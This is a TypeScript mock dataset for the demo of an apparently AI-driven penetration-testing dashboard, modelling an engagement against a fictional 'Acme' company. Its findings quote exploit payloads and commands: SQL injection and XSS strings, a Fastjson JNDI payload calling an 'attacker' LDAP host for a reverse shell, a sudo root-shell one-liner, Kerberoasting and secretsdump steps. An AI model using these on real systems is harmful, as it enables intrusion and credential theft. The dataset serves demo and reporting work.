// Conjunto de datos mock completo para la demo de Vercel (NEXT_PUBLIC_MOCK=1). Las formas siguen el
// contrato actual del backend en lib/api.ts + lib/types.ts. Todos los datos son estáticos y
// coherentes entre sí (una empresa "Acme", algunas tareas, hallazgos, grafo de exploración,
// sesiones/actividad, tráfico, agentes, etc.) para que todas las páginas se vean con contenido.

import type {
  Activity,
  Agent,
  AgentDetail,
  Asset,
  Audit,
  Company,
  Conversation,
  ConvTokenSummary,
  DailyTokenBucket,
  Edge,
  Finding,
  FindingAsset,
  InterceptApprovalRow,
  InterceptAudit,
  InterceptPending,
  InterceptRule,
  LLMPoolStatus,
  LLMProfile,
  LLMTask,
  MCPServer,
  MCPTool,
  MissingSkill,
  PromptVar,
  PromptVersion,
  SessionTokenUsage,
  Settings,
  SkillCall,
  SkillItem,
  Stats,
  Task,
  TaskCategory,
  TaskNode,
  TaskTemplate,
  TokenTotal,
  TokenUsage,
  Tool,
  TrafficDetail,
  TrafficHost,
  TrafficResp,
} from "@/lib/types";

const T = (iso: string) => iso; // auxiliar de legibilidad para las marcas de tiempo

// ── Tareas ─────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

export const tasks: Task[] = [
  {
    id: "t-acme-web",
    category_id: 1,
    category_name: "Evaluación externa",
    description: "Pentest externo del sitio web y el backend de Acme (acme.com)",
    goal: "Obtener privilegios de administrador en acme.com y verificar el acceso a datos sensibles de usuarios.",
    status: "running",
    created_at: T("2026-07-24T09:12:00Z"),
    created_unix: 1785489120,
    last_activity: T("2026-07-26T03:58:22Z"),
    last_activity_unix: 1785643102,
    paused: false,
    active: true,
    in_flight: 3,
    findings: { critical: 1, high: 2, medium: 1, low: 0 },
    stalled: false,
    goals_total: 5,
    goals_met: 2,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 1284500, output_tokens: 96320, cache_read_tokens: 890400, cache_write_tokens: 132000 },
  },
  {
    id: "t-acme-api",
    category_id: 2,
    category_name: "Proyecto especial de API",
    description: "api.acme.com: pruebas de escalada de privilegios e inyección",
    goal: "Evaluar riesgos de IDOR e inyección en los endpoints de pedidos/usuarios de api.acme.com.",
    status: "running",
    created_at: T("2026-07-25T14:05:00Z"),
    created_unix: 1785592500,
    last_activity: T("2026-07-26T03:40:10Z"),
    last_activity_unix: 1785642010,
    paused: false,
    active: false,
    in_flight: 2,
    findings: { critical: 0, high: 1, medium: 1, low: 0 },
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web"],
    tokens: { input_tokens: 642300, output_tokens: 51200, cache_read_tokens: 401000, cache_write_tokens: 60000 },
  },
  {
    id: "t-shop-pay",
    category_id: 2,
    category_name: "Proyecto especial de API",
    description: "shop.acme.com: flujo de pagos y pedidos",
    goal: "Evaluar riesgos de privilegios, manipulación de montos y condiciones de carrera en las API de pagos y pedidos.",
    status: "paused",
    created_at: T("2026-07-22T08:30:00Z"),
    created_unix: 1785313800,
    last_activity: T("2026-07-23T18:40:10Z"),
    last_activity_unix: 1785436810,
    paused: true,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "paused",
    llm_profile_id: 2,
    llm_profile_ids: [2, 1],
    active_llm_profile_id: 2,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web", "t-acme-api"],
    tokens: { input_tokens: 233000, output_tokens: 18700, cache_read_tokens: 120000, cache_write_tokens: 22000 },
  },
  {
    id: "t-vpn-edge",
    category_id: 1,
    category_name: "Evaluación externa",
    description: "Reconocimiento de la superficie expuesta (VPN / servicios de borde)",
    goal: "Identificar servicios externos explotables expuestos por acme.com.",
    status: "done",
    created_at: T("2026-07-18T08:00:00Z"),
    created_unix: 1784966400,
    completed_at: T("2026-07-20T22:11:00Z"),
    completed_unix: 1785190260,
    last_activity: T("2026-07-20T22:11:00Z"),
    last_activity_unix: 1785190260,
    paused: false,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 3,
    goals_met: 3,
    engine_mode: "idle",
    llm_profile_id: 1,
    llm_profile_ids: [1],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 512000, output_tokens: 40100, cache_read_tokens: 300000, cache_write_tokens: 41000 },
  },
];

export const taskCategories: TaskCategory[] = [
  {
    id: 1,
    name: "Evaluación externa",
    task_count: 2,
    created_at: T("2026-07-18T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: "Proyecto especial de API",
    task_count: 2,
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const taskTemplates: TaskTemplate[] = [
  {
    id: 1,
    name: "Pentest web externo",
    description:
      "Hacer pruebas de penetración de caja negra sobre lo que el objetivo expone a internet: sitios, API y entradas de administración habituales.",
    goal: "Identificar y validar problemas de seguridad que puedan llevar a acceso no autorizado, fuga de datos sensibles o compromiso del servidor.",
    created_at: T("2026-07-20T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: "Evaluación de escalada de privilegios en la API",
    description:
      "Probar de forma dirigida la autenticación, la autorización a nivel de objeto y los límites de rol de la API objetivo.",
    goal: "Verificar la presencia de IDOR, escalada de privilegios horizontal y vertical, y riesgos de acceso masivo a datos.",
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => ({
    input_tokens: a.input_tokens + (t.tokens?.input_tokens ?? 0),
    output_tokens: a.output_tokens + (t.tokens?.output_tokens ?? 0),
    cache_read_tokens: a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0),
    cache_write_tokens: a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0),
  }),
  { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
);

// ── Estadísticas ───────────────────────────────────────────────────────────
export function stats(
  taskId?: string,
  state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {},
): Stats & { active_task?: unknown } {
  const taskList = state.tasks ?? tasks;
  const findingList = state.findings ?? findings;
  const base: Stats = {
    assets: assets.length,
    engine_mode: "exploring",
    llm_configured: true,
    roe_enabled: true,
    findings_confirmed: findingList.filter((f) => f.severity !== "low").length,
  };
  const selectedTaskID = taskId ?? state.activeTask ?? ACTIVE_TASK;
  const t = taskList.find((item) => item.id === selectedTaskID);
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    findings_confirmed: findingList.filter((f) => f.task_id === t.id).length,
    active_task: {
      id: t.id,
      in_flight: t.in_flight,
      goals_total: t.goals_total,
      goals_met: t.goals_met,
      engine_mode: t.engine_mode,
      paused: t.paused,
    },
  };
}

// ── Empresa + activos (nuevo modelo unificado) ───────────────────────────────
export const companies: Company[] = [
  {
    id: 1,
    name: "Acme Corp",
    logo: "",
    asset_count: 18,
    scope: [
      { id: 1, company_id: 1, kind: "domain", domain: "acme.com", raw: "acme.com", reason: "Dominio principal" },
      { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
      { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
    ],
  },
];

export const assets: Asset[] = [
  {
    id: 1,
    type: "root_domain",
    company_id: 1,
    task_ids: [1],
    domain: "acme.com",
    root_domain: "acme.com",
    icp: "Registro ICP de Beijing 2021xxxx",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:00:00Z"),
  },
  {
    id: 2,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "www.acme.com",
    root_domain: "acme.com",
    record_type: "CNAME",
    record_value: "acme.com",
    last_seen: T("2026-07-26T02:01:00Z"),
  },
  {
    id: 3,
    type: "subdomain",
    company_id: 1,
    task_ids: [2],
    domain: "api.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.11"],
    last_seen: T("2026-07-26T02:02:00Z"),
  },
  {
    id: 4,
    type: "subdomain",
    company_id: 1,
    task_ids: [3],
    domain: "shop.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.12"],
    last_seen: T("2026-07-26T02:03:00Z"),
  },
  {
    id: 5,
    type: "subdomain",
    company_id: 1,
    task_ids: [4],
    domain: "vpn.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["198.51.100.20"],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 6,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "admin.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:04:00Z"),
  },
  {
    id: 7,
    type: "ip",
    company_id: 1,
    task_ids: [1, 2],
    ip: "203.0.113.10",
    c_segment: "203.0.113.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 443, service: "https" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-26T02:05:00Z"),
  },
  {
    id: 8,
    type: "ip",
    company_id: 1,
    task_ids: [2],
    ip: "203.0.113.11",
    c_segment: "203.0.113.0",
    open_ports: [{ port: 443, service: "https" }],
    last_seen: T("2026-07-26T02:06:00Z"),
  },
  {
    id: 9,
    type: "ip",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    c_segment: "198.51.100.0",
    open_ports: [
      { port: 443, service: "https" },
      { port: 500, service: " isakmp" },
    ],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 10,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "203.0.113.10",
    port: 443,
    service_type: "https",
    service_name: "nginx/1.24.0",
    last_seen: T("2026-07-26T02:07:00Z"),
  },
  {
    id: 11,
    type: "service",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    port: 22,
    service_type: "ssh",
    service_name: "OpenSSH 8.9p1",
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 12,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com",
    app_name: "Sitio oficial de Acme",
    category: "corp",
    status_code: 200,
    content_length: 48213,
    page_title: "Acme Corp: sitio web corporativo",
    technologies: ["Nginx", "React", "Cloudflare"],
    favicon_mmh3: "-1580860059",
    last_seen: T("2026-07-26T02:08:00Z"),
  },
  {
    id: 13,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com",
    app_name: "Panel de administración",
    category: "admin",
    status_code: 200,
    content_length: 12044,
    page_title: "Inicio de sesión del panel de Acme",
    technologies: ["Nginx", "Vue", "Element-UI"],
    last_seen: T("2026-07-26T02:09:00Z"),
  },
  {
    id: 14,
    type: "app",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com",
    app_name: "API REST",
    category: "api",
    status_code: 401,
    content_length: 45,
    page_title: "",
    technologies: ["Kong", "Node.js"],
    last_seen: T("2026-07-26T02:10:00Z"),
  },
  {
    id: 15,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/orders",
    method: "GET",
    status_code: 200,
    params: [
      { name: "id", in: "query" },
      { name: "page", in: "query" },
    ],
    last_seen: T("2026-07-26T02:11:00Z"),
  },
  {
    id: 16,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/users/me",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-26T02:12:00Z"),
  },
  {
    id: 17,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com/login",
    method: "POST",
    status_code: 200,
    params: [{ name: "username" }, { name: "password" }],
    last_seen: T("2026-07-26T02:13:00Z"),
  },
  {
    id: 18,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com/search",
    method: "GET",
    status_code: 200,
    params: [{ name: "q", in: "query" }],
    last_seen: T("2026-07-26T02:14:00Z"),
  },
  // Activos de la red interna (descubrimiento lateral DMZ→red interna)
  {
    id: 19,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.0.20.15",
    c_segment: "10.0.20.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-25T15:40:00Z"),
  },
  {
    id: 20,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    c_segment: "10.10.10.0",
    open_ports: [
      { port: 88, service: "kerberos" },
      { port: 389, service: "ldap" },
      { port: 445, service: "smb" },
    ],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 21,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.5",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 445, service: "smb" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 22,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 8080, service: "http-proxy" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 23,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    port: 8080,
    service_type: "http",
    service_name: "Jenkins 2.289",
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 24,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    port: 445,
    service_type: "smb",
    service_name: "Windows Server 2019 DC",
    last_seen: T("2026-07-25T23:55:00Z"),
  },
  {
    id: 25,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080",
    app_name: "Jenkins (Internal)",
    category: "ci",
    status_code: 200,
    content_length: 14200,
    page_title: "Panel de Jenkins",
    technologies: ["Jenkins", "Java"],
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 26,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080/script",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-25T21:35:00Z"),
  },
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => {
  m[a.type] = (m[a.type] ?? 0) + 1;
  return m;
}, {});

// assetRef convierte el id de un activo en la referencia de activo que cuelga de un finding (label
// se toma en el mismo orden que coverageNodeLabel del backend: URL > dominio > IP > nombre de la
// aplicación). El árbol de la vista «Por activo» se apoya en estas referencias para colgar los
// hallazgos de los activos.
function assetRef(id: number): FindingAsset {
  const asset = assets.find((candidate) => candidate.id === id);
  if (!asset) throw new Error(`mock assetRef: unknown asset ${id}`);
  return {
    id: String(id),
    type: asset.type,
    label: asset.url || asset.domain || asset.ip || asset.app_name || String(id),
  };
}

// ── Hallazgos ────────────────────────────────────────────────────────────────
export const findings: Finding[] = [
  {
    id: "f-1",
    assets: [assetRef(18)],
    vulnclass: "Inyección SQL",
    name: "Inyección SQL basada en errores en la API de búsqueda del sitio oficial",
    severity: "high",
    status: "pending",
    report:
      '## Vulnerability Overview\n\n`www.acme.com/search`: the `q` parameter is vulnerable to error-based MSSQL SQL injection (exposes DB version, schema, and data).\n\n## Impact\n\n- Readable `acme_prod` Database table schema and user/order data\n- Error messages aid rapid exploit construction, high risk\n\n## Reproduction Steps\n\n1. Trigger error injection:\n\n```\nGET /search?q=1\' AND 1=CONVERT(int,@@version)--\n```\n\n2. Response echoes MSSQL version error, confirming injectability\n3. Further enumerate libraries: `sqlmap -u "https://www.acme.com/search?q=1" --dbs`\n\n## Fix recommendation\n\n- Switch entirely to parameterized queries / prepared statements, eliminate string concatenation\n- Disable detailed error messages in production\n- Use least-privilege database accounts, disable unnecessary ones `xp_cmdshell` Including dangerous extensions\n',
    summary: "www.acme.com/search: el parámetro q causa una inyección SQL basada en errores",
    evidence:
      "GET /search?q=1' AND 1=CONVERT(int,@@version)-- → Devuelve un error de versión de MSSQL y revela la estructura de la base de datos.",
    intent_id: "i-2",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-26T01:20:00Z"),
  },
  {
    id: "f-2",
    assets: [assetRef(15)],
    vulnclass: "IDOR",
    severity: "high",
    status: "pending",
    summary: "api.acme.com/v1/orders?id= permite leer pedidos de otros sin autorización",
    evidence:
      "Cambiar id=1001 por id=1002 devuelve el pedido de otro usuario (con dirección y teléfono) sin comprobar la propiedad.",
    intent_id: "i-5",
    task_id: "t-acme-api",
    task_description: "api.acme.com: pruebas de escalada de privilegios e inyección",
    ts: T("2026-07-26T02:44:00Z"),
  },
  {
    id: "f-3",
    assets: [assetRef(3)],
    vulnclass: "JWT débil",
    severity: "high",
    status: "pending",
    summary: "La API usa JWT con claves débiles que se pueden falsificar por fuerza bruta offline",
    evidence:
      "HS256; la clave 'secret' se descifró en 5 segundos con john → se puede falsificar cualquier 'sub' y escalar privilegios.",
    task_id: "t-acme-api",
    task_description: "api.acme.com: pruebas de escalada de privilegios e inyección",
    ts: T("2026-07-26T03:02:00Z"),
  },
  {
    id: "f-4",
    assets: [assetRef(18)],
    vulnclass: "XSS reflejado",
    severity: "medium",
    status: "pending",
    summary: "La página de búsqueda no escapa el parámetro q: XSS reflejado",
    evidence: "q=<script>alert(document.domain)</script> refleja la entrada sin procesar en el título del resultado.",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T22:10:00Z"),
  },
  {
    id: "f-5",
    assets: [assetRef(2)],
    vulnclass: "Exposed .git",
    severity: "medium",
    status: "pending",
    summary: "www.acme.com expone el directorio .git y se puede recuperar el código fuente",
    evidence:
      "GET /.git/HEAD → 200; con git-dumper se obtiene el código fuente del backend y comentarios con la cadena de conexión a la base de datos.",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T20:30:00Z"),
  },
  {
    id: "f-6",
    assets: [assetRef(17)],
    vulnclass: "Credenciales por defecto",
    severity: "high",
    status: "pending",
    summary: "admin.acme.com: contraseña por defecto del backend admin/admin123",
    evidence: "Inicio de sesión exitoso; se accede al panel de administración para gestionar usuarios y pedidos.",
    intent_id: "i-3",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-26T03:50:00Z"),
  },
  {
    id: "f-7",
    assets: [assetRef(17)],
    vulnclass: "Redirección abierta",
    severity: "low",
    status: "pending",
    summary: "Tras el inicio de sesión, el parámetro 'next' permite redirecciones arbitrarias",
    evidence: "/login?next=https://evil.example: después del inicio de sesión, un 302 redirige a un sitio externo.",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T19:12:00Z"),
  },
  {
    id: "f-8",
    assets: [assetRef(17)],
    vulnclass: "Sin límite de intentos",
    severity: "medium",
    status: "pending",
    summary: "La API de inicio de sesión no tiene límite de intentos y es vulnerable a fuerza bruta",
    evidence: "1000 intentos por minuto sin bloqueo ni captcha.",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T18:40:00Z"),
  },
  {
    id: "f-9",
    assets: [assetRef(16)],
    vulnclass: "Error detallado",
    severity: "low",
    status: "pending",
    summary: "La API devuelve el seguimiento de la pila en los 500 y filtra la ruta y la versión del framework",
    evidence: "Un error 500 devuelve la pila de Node.js y expone rutas absolutas y versiones de dependencias.",
    task_id: "t-acme-api",
    task_description: "api.acme.com: pruebas de escalada de privilegios e inyección",
    ts: T("2026-07-25T23:05:00Z"),
  },
  {
    id: "f-10",
    assets: [assetRef(4)],
    vulnclass: "Componente desactualizado",
    severity: "medium",
    status: "pending",
    summary: "shop usa un componente desactualizado con una vulnerabilidad RCE conocida",
    evidence: "La huella identifica el componente v2.3.1, asociado al problema de deserialización RCE CVE-2024-xxxx.",
    task_id: "t-shop-pay",
    task_description: "shop.acme.com: flujo de pagos y pedidos",
    ts: T("2026-07-23T15:00:00Z"),
  },
  // ── Hallazgos de alto riesgo en la cadena de penetración red externa→red interna (tarea activa) ──
  {
    id: "f-11",
    vulnclass: "Credenciales embebidas",
    severity: "high",
    status: "pending",
    summary: "El código fuente filtra credenciales de base de datos embebidas sa/Acme@2021",
    evidence:
      "Con git-dumper se reconstruyó www.acme.com/.git y se obtuvo config.php con la contraseña de la base de datos en texto plano; luego se confirmó que se reutiliza dentro de la red interna.",
    intent_id: "ig",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T20:36:00Z"),
  },
  {
    id: "f-12",
    assets: [assetRef(4)],
    vulnclass: "RCE por deserialización",
    name: "shop: ejecución remota de código por deserialización de Fastjson en el comercio electrónico",
    severity: "critical",
    status: "confirmed",
    report:
      '## Vulnerability Overview\n\nThe `/api/import` endpoint of `shop.acme.com` parses user-controlled JSON using **Fastjson 1.2.24** without enabling `safeMode`. By specifying an arbitrary class with `@type`, an attacker can trigger **JNDI injection → remote command execution**.\n\n## Impact\n\n- An unauthenticated attacker can execute arbitrary commands on the DMZ web server (`www-data@dmz-web01`).\n- When combined with subsequent privilege escalation, this can serve as a foothold for moving laterally into the internal network.\n\n## Reproduction Steps\n\n1. Craft a JNDI payload:\n\n```json\n{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}\n```\n\n2. Send a `POST /api/import` request with `Content-Type: application/json`.\n3. The target performs a DNS lookup to your controlled server, allowing you to obtain a reverse shell.\n\n## Remediation Recommendations\n\n- Upgrade Fastjson to **1.2.83+** and enable `safeMode`.\n- Add authentication and source validation to the `/api/import` endpoint.\n- Apply egress filtering: block business servers from initiating outbound LDAP/RMI connections.',
    summary: "shop.acme.com: ejecución remota de código por deserialización de Fastjson 1.2.24",
    evidence:
      "POST /api/import con una carga JNDI (@type:JdbcRowSetImpl) → callback a dnslog y se obtiene una shell inversa (www-data@dmz-web01).",
    intent_id: "i7",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T15:40:00Z"),
  },
  {
    id: "f-13",
    assets: [assetRef(19)],
    vulnclass: "Escalada de privilegios",
    severity: "high",
    status: "pending",
    summary: "DMZ: un sudo NOPASSWD mal configurado permite escalar privilegios localmente a root",
    evidence:
      "sudo -l muestra (ALL) NOPASSWD: /usr/bin/python3 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' obtiene root directamente.",
    intent_id: "i8",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T16:20:00Z"),
  },
  {
    id: "f-14",
    assets: [assetRef(19), assetRef(21)],
    vulnclass: "Segmentación de red",
    severity: "medium",
    status: "pending",
    summary:
      "Un host de la DMZ con dos tarjetas de red conectado directamente a la red interna, saltándose el aislamiento perimetral",
    evidence:
      "dmz-web01 tiene una segunda tarjeta en 10.10.10.0/24 que permite que la DMZ alcance el controlador de dominio, el servidor de archivos y Jenkins, cruzando la segmentación de red.",
    intent_id: "i9",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T21:00:00Z"),
  },
  {
    id: "f-15",
    assets: [assetRef(26)],
    vulnclass: "RCE sin autenticación",
    severity: "high",
    status: "pending",
    summary: "Jenkins interno: ejecución remota de código en la consola de scripts sin autenticación",
    evidence:
      "GET /script ejecuta Groovy sin iniciar sesión: 'whoami'.execute().text → SYSTEM; exporta cuentas de dominio del almacén de credenciales acme\\svc_deploy.",
    intent_id: "i11",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T21:50:00Z"),
  },
  {
    id: "f-16",
    assets: [assetRef(21)],
    vulnclass: "Kerberoasting",
    severity: "high",
    status: "pending",
    summary: "La cuenta de servicio de dominio svc_sql es vulnerable a Kerberoasting y tiene una contraseña débil",
    evidence:
      "GetUserSPNs pide el TGS de svc_sql y se descifra offline con hashcat -m 13100: Sql@2020; esta cuenta pertenece al grupo de administradores de SQL.",
    intent_id: "i12",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-25T23:20:00Z"),
  },
  {
    id: "f-17",
    assets: [assetRef(20)],
    vulnclass: "Compromiso del dominio",
    name: "Control total del controlador de dominio interno DC01 (administrador de dominio)",
    severity: "critical",
    status: "confirmed",
    report:
      "## Resumen de la vulnerabilidad\n\nUn RCE externo de Fastjson desde internet salta a la DMZ; luego, con escalada de privilegios por sudo, el salto por doble tarjeta de red y el RCE de Jenkins sin autenticación, se obtiene la cuenta de dominio `svc_deploy`, que pertenece a los administradores de dominio, y el control total de **DC01**.\n\n## Impacto\n\n- Se obtuvieron privilegios de administrador de dominio; se pueden controlar todos los hosts y cuentas\n- `secretsdump` exporta todos los hashes NTLM del dominio (incluido `krbtgt`), lo que permite falsificar tickets dorados para persistir\n- Objetivo interno alcanzado\n\n## Pasos de reproducción\n\n1. Con `svc_deploy` iniciar sesión y exportar los hashes:\n\n```\npsexec.py acme/svc_deploy@10.10.10.10\nsecretsdump.py acme/svc_deploy@10.10.10.10\n```\n\n2. Se obtuvo SYSTEM en DC01 y se exportaron todos los hashes del dominio\n\n## Recomendación de corrección\n\n- Consolidar los permisos de la cuenta de servicio, quitarla de los administradores de dominio y aplicar gestión por niveles (tiering)\n- Restablecer dos veces seguidas `krbtgt` y rotar las contraseñas fuertes de las cuentas de servicio\n- Corregir el aislamiento perimetral DMZ→red interna y la cadena de RCE/escalada de privilegios mencionada",
    summary: "Controlador de dominio DC01 comprometido (administrador de dominio); objetivo interno alcanzado",
    evidence:
      "svc_deploy es miembro de los administradores de dominio; se usó psexec.py para entrar en DC01 como SYSTEM; secretsdump exportó todos los hashes NTLM (incluido krbtgt) y se logró el control del objetivo.",
    intent_id: "i13",
    task_id: "t-acme-web",
    task_description: "Pentest externo del sitio web y el backend de Acme",
    ts: T("2026-07-26T00:20:00Z"),
  },
];

// ── Grafo de exploración (tarea activa) ──────────────────────────────────────
// Modelo vigente: la raíz es fact/state=origin (se muestra como «Punto de partida»); payload es una
// cadena JSON: en goal se toma text y en los demás summary. Estructura: raíz→objetivo(spawns)→
// intención(spawns)→hecho/vulnerabilidad(yields), vulnerabilidad→objetivo(proves),
// pista→intención(derived_from).
const P = (o: Record<string, string>) => JSON.stringify(o);

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: [
    {
      id: "root",
      type: "fact",
      payload: P({ summary: "Raíz: red externa de acme.com → penetración profunda en la red interna" }),
      priority: 0,
      state: "origin",
      origin: "system",
      ts: T("2026-07-24T09:12:00Z"),
    },

    // ── Objetivos (los descompone el agente goals y, según los hallazgos, se amplían hasta el blanco
    // de la red interna) ──
    {
      id: "g1",
      type: "goal",
      payload: P({ text: "Obtener acceso de administrador al backend de acme.com" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g2",
      type: "goal",
      payload: P({ text: "Leer datos sensibles de los usuarios" }),
      priority: 8,
      state: "open",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g3",
      type: "goal",
      payload: P({ text: "Se penetró la DMZ desde la red externa y se estableció un punto de apoyo interno" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T14:10:00Z"),
    },
    {
      id: "g4",
      type: "goal",
      payload: P({
        text: "Movimiento lateral dentro de la red; se comprometió el controlador de dominio interno DC01",
      }),
      priority: 10,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T20:00:00Z"),
    },

    // ── Capa 1 · Reconocimiento externo / vulnerabilidades externas ──
    {
      id: "i1",
      type: "intent",
      payload: P({ summary: "acme.com: enumeración de subdominios y escaneo de puertos" }),
      priority: 6,
      state: "done",
      origin: "planner",
      ts: T("2026-07-24T09:20:00Z"),
    },
    {
      id: "i2",
      type: "intent",
      payload: P({ summary: "admin: prueba de contraseñas por defecto/débiles del backend" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-26T03:30:00Z"),
    },
    {
      id: "i3",
      type: "intent",
      payload: P({ summary: "Se enumeraron funciones del backend y API de datos de usuarios" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:55:00Z"),
    },
    {
      id: "i4",
      type: "intent",
      payload: P({ summary: "www.acme.com/search: detección de inyección SQL en la página" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:00:00Z"),
    },
    {
      id: "i5",
      type: "intent",
      payload: P({ summary: "api.acme.com: prueba de IDOR en la API de pedidos" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T02:30:00Z"),
    },
    {
      id: "ig",
      type: "intent",
      payload: P({ summary: "www.acme.com .git: fuga de código fuente y extracción de credenciales embebidas" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:20:00Z"),
    },

    // ── Capa 2 · Entrar a la DMZ y establecer un punto de apoyo ──
    {
      id: "i6",
      type: "intent",
      payload: P({ summary: "shop.acme.com: huella de componentes y mapeo de CVE" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T14:20:00Z"),
    },
    {
      id: "i7",
      type: "intent",
